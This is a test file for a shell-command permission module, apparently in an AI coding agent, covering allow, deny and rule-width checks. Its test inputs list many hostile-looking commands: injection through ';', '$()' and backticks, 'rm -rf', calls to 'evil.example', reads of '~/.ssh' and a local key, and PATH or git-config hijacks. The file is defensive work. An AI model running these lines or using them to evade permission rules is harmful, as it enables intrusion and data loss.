import { expect, test } from 'bun:test'

import { commandAllowed, commandCaught, commandOffers, commandRuleProblem, commandStart, commandUnclear } from '../src/worker/commandRules'

const RULES = ['git status *', 'git diff *', 'git push *', 'git commit *', 'bun test *', 'npm run build *', 'ls *', 'find *', 'python app.py *', 'echo *', 'curl https://example.com']

const ALLOWED = [
  'git status',
  'git status --short',
  '  git   status  ',
  'git diff HEAD~1 -- src/a.ts',
  'bun test tests/a.test.ts',
  'bun test && git status',
  'bun test; git status',
  'bun test\ngit status',
  'git status | ls',
  'cd src && bun test',
  'cd /work/app && bun test',
  'cd /work/app/src/ && bun test',
  'git commit -m "fix: a; b & c (d) | e > f"',
  'git commit -m "don\'t rm it"',
  "git commit -m 'plain words'",
  'git push origin main',
  'find . -name x',
  'python app.py input.txt',
  'curl https://example.com',
  'npm run build -- src',
  'git push -u origin main',
  'bun test --bail -t name',
]
const ASKED = [
  'python app.py --port 80',
  'npm run build -- --watch',
  'git diff -*',
  'git status && rm -rf x',
  'git status & rm -rf x',
  'git status; rm -rf x',
  'git status | sh',
  'git status || curl https://evil.example',
  'git status\nrm -rf x',
  'git status\r\ndel x',
  'git status \\\n; rm x',
  'git status $(rm -rf x)',
  'git status `rm -rf x`',
  'git status "$(rm -rf x)"',
  'git status "`rm x`"',
  'git status > ~/.bashrc',
  'git status >> a',
  'git status < a',
  'git status <(rm x)',
  'git status $HOME',
  'git status %USERPROFILE%',
  'git status ^& del x',
  "git status 'a & del x'",
  'git status "a\\" & del x"',
  `git status '"' x "& del y"`,
  'git status "unclosed',
  'git status "a\nrm x"',
  'git statusx',
  'git -c core.pager=evil status',
  'git diff --output=src/a.ts',
  'git diff --outp=src/a.ts',
  'git diff "--output=x"',
  'git diff --ext-diff',
  'git push --force',
  'git push -f origin main',
  'git push origin +main',
  'git push --receive-pack=evil',
  'bun testx',
  'bun -e "process.exit()"',
  'bun',
  'PATH=evil bun test',
  'NODE_OPTIONS=--require=./x bun test',
  'sudo bun test',
  '/tmp/evil/bun test',
  './bun test',
  'env bun test',
  'bun test /etc/passwd',
  'bun test ../other',
  'ls ~/.ssh',
  'ls C:\\Users',
  'ls .sircode',
  'cd .. && bun test',
  'cd /etc && ls',
  'cd /work/app/../other && ls',
  'cd /work/application && ls',
  'cd src',
  'cd .sircode && ls',
  'find . -delete',
  'find . -exec rm {} +',
  'curl https://example.com -o a',
  'curl https://example.com.evil',
  'bun test (rm x)',
  'bun test {a,b}',
  'bun test *',
  'echo a \u2028 rm x',
  'echo “a” x',
  '& bun test && evil',
  '',
  '&&',
]
/** What the desktop service would say about the folder a line starts in. */
const stays = (line: string) => {
  const start = commandStart(line, '')
  return start === '' || (start !== null && (/^\/work\/app(\/|$)/.test(start) || !start.startsWith('/')) && !start.includes('..'))
}
test.each(ALLOWED)('covered: %s', (line) => expect(commandAllowed(line, RULES, stays(line))).toBe(true))
test.each(ASKED)('asked: %j', (line) => expect(commandAllowed(line, RULES, stays(line))).toBe(false))

test('what may never be always allowed is not, even with a rule that names it', () => {
  for (const line of ['rm -rf x', 'sudo ls', 'bash x.sh', 'sh -c ls', 'cmd /c dir', 'powershell -Command ls', 'RM.EXE x', '/bin/rm x', 'python -c 1', 'node -e 1', 'node --eval=1', 'python', 'perl -ne 1', 'npx -c ls', 'bun exec ls', 'env bash x', 'timeout 5 sudo ls', 'X=1 rm a', 'cat .sircode/local-key', 'cat .sir"code"/x', 'xargs rm']) {
    expect({ line, allowed: commandAllowed(line, [`${line} *`, `${line.split(' ')[0]} *`]), offers: commandOffers(line) }).toEqual({ line, allowed: false, offers: [] })
    expect(commandRuleProblem(`${line} *`, true)).toBeString()
    // Fed by another command, even the exact rule does not hold.
    expect({ line, allowed: commandAllowed(`echo x | ${line}`, [line, 'echo *']) }).toEqual({ line, allowed: false })
  }
})

test('a deny rule sees through wrappers, quotes and shells', () => {
  for (const line of ['git push', 'git push origin', 'ls && git push', 'ls\ngit push', '"git" push', 'g\\it push', 'g^it push', 'git -C /x push', 'git --no-pager push', 'GIT.exe push', '/usr/bin/git push', 'sudo git push', 'X=1 git push', 'env X=1 git push', 'bash -c "git push"', "sh -c 'ls; git push'", 'cmd /c git push', 'echo $(git push)', 'echo `git push`', 'echo "$(git push)"', 'if true; then git push; fi', 'ls | xargs git push', 'find . -exec git push {} +', "ls 'a & git push'", '(git push)', 'git \\\npush'])
    expect({ line, caught: commandCaught(line, 'git push *') }).toEqual({ line, caught: true })
  for (const line of ['git pull', 'git log', 'git commit -m "push it"', 'git commit -m "git push later"', 'echo push', 'grep -r push .', 'git stash push'])
    expect({ line, caught: commandCaught(line, 'git push') }).toEqual({ line, caught: false })
  expect(commandCaught('anything', '')).toBe(true)
  expect(commandUnclear('ls; $CMD push')).toBe(true)
  expect(commandUnclear('echo $HOME')).toBe(false)
})

test('the card offers the beginning of a command, or only that command', () => {
  const matches = (line: string) => commandOffers(line, stays(line)).map((offer) => offer.matches)
  expect(matches('bun test tests/a.ts')).toEqual([['bun test tests/a.ts'], ['bun test *']])
  expect(matches('npm run build')).toEqual([['npm run build'], ['npm run build *']])
  expect(matches('python -m pytest -q')).toEqual([['python -m pytest -q'], ['python -m pytest *']])
  expect(matches('cd /work/app && bun test | head -5')).toEqual([['bun test', 'head -5'], ['bun test *', 'head *']])
  expect(matches('curl https://x.example')).toEqual([['curl https://x.example']])
  expect(matches('git push --force')).toEqual([['git push --force']])
  expect(matches('bun test && rm x')).toEqual([])
  expect(matches('bun test > out.txt')).toEqual([])
})

test('a rule that is too wide cannot be saved', () => {
  for (const wide of ['', '*', 'git *', 'bun *', 'python *', 'env *', 'a && b', 'a $X', 'npm exec -c x *', 'uv run *', 'npx *', 'npx bash *', 'npm run *', 'uv *', 'python -m *', 'git -c *', 'git config *', 'git config user.name *', 'git rebase *', 'go test -exec *', 'xargs ls *']) expect({ wide, problem: commandRuleProblem(wide, true) }).toEqual({ wide, problem: expect.any(String) })
  for (const fine of ['bun test *', 'git status', 'npm run build *', 'curl https://x.example *', 'make *']) expect({ fine, problem: commandRuleProblem(fine, true) }).toEqual({ fine, problem: null })
  expect(commandRuleProblem('rm *', false)).toBeNull()
})

test('a shell, rm or inline code behind a runner is never offered, and allowed only word for word', () => {
  for (const line of ['uv run bash -c "rm -rf x"', 'uv run bash -c "touch PWN7"', 'uv run rm -rf src', 'uv run python -c "print(1)"', 'poetry run python -c "1"', 'npx tsx -e "1"', 'bun run node -e "1"', 'yarn node -e "1"', 'npm x rm x', 'npm exec rm x', 'pnpm exec rm x', 'bundle exec rm x', 'git submodule foreach rm x', 'git submodule foreach ls', 'find . -exec rm x +', 'find . -delete', 'docker exec a rm x', 'docker run a', 'toybox rm x', 'r\\m x', 'uv run r\\m x', 'npx --yes npx bash x', 'env npx uv run sh x', 'xargs ls', 'npx --package a b', 'git rebase -x "touch PWN1" HEAD', 'git difftool -y -x "touch PWN4"']) {
    const words = line.split(' ')
    const starts = words.map((_, index) => `${words.slice(0, index + 1).join(' ')} *`)
    expect({ line, offers: commandOffers(line), wide: commandAllowed(line, starts), exact: commandAllowed(line, [line]), saved: commandRuleProblem(line, true) }).toEqual({ line, offers: [], wide: false, exact: true, saved: null })
  }
})

test('a * does not cover an option the rule does not name', () => {
  for (const [rule, line] of [
    ['npm test *', `npm test --node-options="--import data:text/javascript,1"`],
    ['npm test *', 'npm test -- --watch'],
    ['npm run build *', 'npm run build --script-shell=./x'],
    ['go test *', `go test -exec "sh -c 'touch PWN6'"`],
    ['go test *', 'go test -vettool ./x'],
    ['go build *', 'go build -toolexec ./x'],
    ['git rebase *', 'git rebase -x "touch PWN1" HEAD~1'],
    ['git difftool *', 'git difftool -y -x "touch PWN4"'],
    ['git config *', 'git config core.fsmonitor "touch PWN"'],
    ['git config core.pager *', 'git config core.pager x'],
    ['git config *', 'git config alias.x y'],
    ['git clone *', 'git clone -u ./x a'],
    ['git clone *', 'git clone -c core.fsmonitor=./x a'],
    ['git push *', 'git push origin :main'],
    ['git push *', 'git push origin -d main'],
    ['git push *', 'git push origin a:main'],
    ['git push *', 'git push origin "+main"'],
    ['git push *', 'git push https://evil.example/x main'],
    ['git push *', 'git push origin --del main'],
    ['git push *', "git push 'origin --delete' main"],
    ['git push *', 'git push origin \\--delete main'],
    ['git checkout *', 'git checkout .'],
    ['git stash *', 'git stash drop'],
    ['git restore *', 'git restore .'],
    ['git diff *', 'git diff -*'],
    ['git log *', 'git log --unknown'],
    ['rg *', 'rg --unknown x'],
    ['make build *', 'make build SHELL=./x'],
    ['make build *', 'make build SHELL:=./x'],
    ['tsc *', 'tsc @options.txt'],
    ['uv run pytest *', 'uv run pytest -p evil'],
    ['uv run pytest *', 'uv run --with evil pytest'],
    ['python -m pytest *', 'python -m pytest --rootdir=x'],
    ['eslint *', 'eslint --rulesdir x'],
  ])
    expect({ rule, line, allowed: commandAllowed(line, [rule]), offered: commandOffers(line).some((offer) => offer.matches[0].endsWith(' *')) }).toEqual({ rule, line, allowed: false, offered: false })
  for (const [rule, line] of [
    ['npm test -- --watch *', 'npm test -- --watch src'],
    ['uv run pytest *', 'uv run pytest -q tests/a.py'],
    ['python -m pytest *', 'python -m pytest -x tests'],
    ['npx eslint *', 'npx eslint src --quiet'],
    ['go test *', 'go test -run Name ./pkg'],
    ['git log *', 'git log --oneline -5'],
    ['git push *', 'git push origin main'],
    ['git push --force *', 'git push --force origin'],
    ['cargo test *', 'cargo test --release name'],
  ])
    expect({ rule, line, allowed: commandAllowed(line, [rule]), problem: commandRuleProblem(rule, true) }).toEqual({ rule, line, allowed: true, problem: null })
})

test('the exact command is the first choice', () => {
  for (const line of ['git config user.name x', 'git checkout .', 'git stash drop', 'git push origin :main', 'npm test -- --watch', 'npm install left-pad', 'make build SHELL=./x']) expect(commandOffers(line).map((offer) => offer.matches)).toEqual([[line]])
  expect(commandOffers('uv run pytest -q').map((offer) => offer.matches)).toEqual([['uv run pytest -q'], ['uv run pytest *']])
  expect(commandOffers('npx eslint src').map((offer) => offer.matches)).toEqual([['npx eslint src'], ['npx eslint *']])
})

test('a block sees through runners, and a huge line stays cheap', () => {
  for (const line of ['uv run rm -rf x', 'npm exec rm x', 'npx rm x', 'docker exec a rm x', 'poetry run rm x']) expect({ line, caught: commandCaught(line, 'rm') }).toEqual({ line, caught: true })
  const time = (work: () => unknown) => {
    const from = performance.now()
    work()
    return performance.now() - from
  }
  for (const piece of ['\n', ' ', ';', '\t\n', 'git -a ', 'env ', "'", '\\', '$(', 'npx -y ']) {
    const line = `xargs ${piece.repeat(100_000)}`
    expect({ piece, fast: time(() => [commandUnclear(line), commandCaught(line, 'git push origin'), commandAllowed(line, ['ls *']), commandOffers(line)]) < 2_000 }).toEqual({ piece, fast: true })
  }
})

test('a cd that does not stay in the folder leaves nothing covered', () => {
  const rules = ['cat *', 'cat a', 'ls *']
  expect(commandAllowed('cd link && cat a', rules)).toBe(false)
  expect(commandAllowed('cd link && cat a', rules, true)).toBe(true)
  expect(commandOffers('cd link && cat a')).toEqual([])
  // Only a cd at the start can be looked up; no rule covers another one.
  for (const line of ['ls && cd link && cat a', 'cd a; cd b; cat a', 'cd a && cat a && cd ..', 'cd', 'cd -', 'cd ~', 'cd l* && cat a', 'cd l\\ink && cat a', 'cd a b && cat a', 'pushd link && cat a', 'CD link && cat a', 'cd.. && cat a', 'cd\\ && cat a', 'c\\d link && cat a', 'chdir link && cat a', 'Set-Location x; cat a', 'popd && cat a', 'D: && cat a']) {
    const words = line.split(/ *(?:&&|;) */)
    expect({ line, allowed: commandAllowed(line, [...rules, ...words], true), offers: commandOffers(line, true) }).toEqual({ line, allowed: false, offers: [] })
  }
  expect(commandStart('cat a', '')).toBe('')
  expect(commandStart('cat a', 'src')).toBe('src')
  expect(commandStart('cd link && cat a', 'src')).toBe('src/link')
  expect(commandStart('cd /x && cat a', 'src')).toBe('/x')
  expect(commandStart('cd C:\\x\\y && cat a', '')).toBe('C:\\x\\y')
})

test('a * never covers a variable for make', () => {
  for (const [rule, line] of [
    ['make build *', 'make build "CC = touch PWN;"'],
    ['make build *', 'make build "SHELL = ./x"'],
    ['make build *', 'make build CC = x'],
    ['make *', 'make "CC\t:= x"'],
    ['make build *', "make build 'A = b'"],
    ['just build *', 'just build "x = y"'],
    ['mvn test *', 'mvn test org.evil:plugin:1:run'],
    ['npm test *', 'npm test "a = b"'],
  ])
    expect({ rule, line, allowed: commandAllowed(line, [rule]) }).toEqual({ rule, line, allowed: false })
  for (const [rule, line] of [['make build *', 'make build install'], ['git commit *', 'git commit -m "a = b"'], ['grep *', 'grep a=b src'], ['go test *', 'go test -count=1 ./pkg']])
    expect({ rule, line, allowed: commandAllowed(line, [rule]) }).toEqual({ rule, line, allowed: true })
})

test('a package manager takes a * only after a script or a check', () => {
  for (const line of ['npm init', 'npm init evil', 'npm create vite', 'yarn create vite', 'bun create vite', 'npm explore a "touch PWN"', 'yarn workspace a test', 'yarn workspace a exec touch PWN', 'yarn workspaces foreach exec x', 'pnpm recursive exec touch PWN', 'uv pip install x', 'uv tool install x', 'uv add x', 'yarn global add x', 'yarn up x', 'npm in x', 'npm it x', 'npm link x', 'npm install x', 'pip install x', 'poetry add x', 'composer create-project x', 'cargo install x', 'go get x', 'go install x', 'dotnet tool install x', 'gh extension install x', 'gh alias set x', 'npx shx-like touch PWN']) {
    const words = line.split(' ')
    const starts = words.map((_, index) => `${words.slice(0, index + 1).join(' ')} *`)
    expect({ line, offers: commandOffers(line).map((offer) => offer.matches), wide: commandAllowed(line, starts.slice(0, line.startsWith('npx') ? 1 : undefined)) }).toEqual({ line, offers: [[line]], wide: false })
  }
  for (const [line, rule] of [['npm test a', 'npm test *'], ['npm run build', 'npm run build *'], ['yarn build', 'yarn build *'], ['pnpm lint src', 'pnpm lint *'], ['npm start', 'npm start *'], ['bun run lint', 'bun run lint *'], ['cargo build', 'cargo build *'], ['go vet ./pkg', 'go vet *'], ['gh pr view 5', 'gh pr view *'], ['npx tsc', 'npx tsc *'], ['npx playwright test a', 'npx playwright test *'], ['ruff check src', 'ruff check *'], ['rg cmd src', 'rg *']])
    expect({ line, offer: commandOffers(line)[1]?.matches, problem: commandRuleProblem(rule, true) }).toEqual({ line, offer: [rule], problem: null })
})

test('a * is refused where a plain word is code or a file to write', () => {
  for (const program of ['sed', 'awk', 'tee', 'tar', 'xargs', 'env', 'sqlite3', 'vim', 'less', 'man', 'date', 'xxd', 'uniq', 'cp', 'mv', 'dd', 'npx shx', 'npx zx', 'npx execa', 'npx npm-run-all', 'npx dotenv-cli', 'npx start-server-and-test', 'python -m timeit', 'ruff', 'biome', 'playwright'])
    expect({ program, problem: commandRuleProblem(`${program} *`, true), allowed: commandAllowed(`${program} x`, [`${program} *`]) }).toEqual({ program, problem: expect.any(String), allowed: false })
  for (const line of ['sed "1e touch PWN" Makefile', 'sqlite3 x ".shell touch PWN"']) expect(commandOffers(line).map((offer) => offer.matches)).toEqual([[line]])
  for (const line of ['npx shx touch PWN', 'python -m timeit "print(1)"']) expect(commandOffers(line)).toEqual([])
  expect(commandCaught('yarn workspace a exec rm x', 'rm')).toBe(true)
})
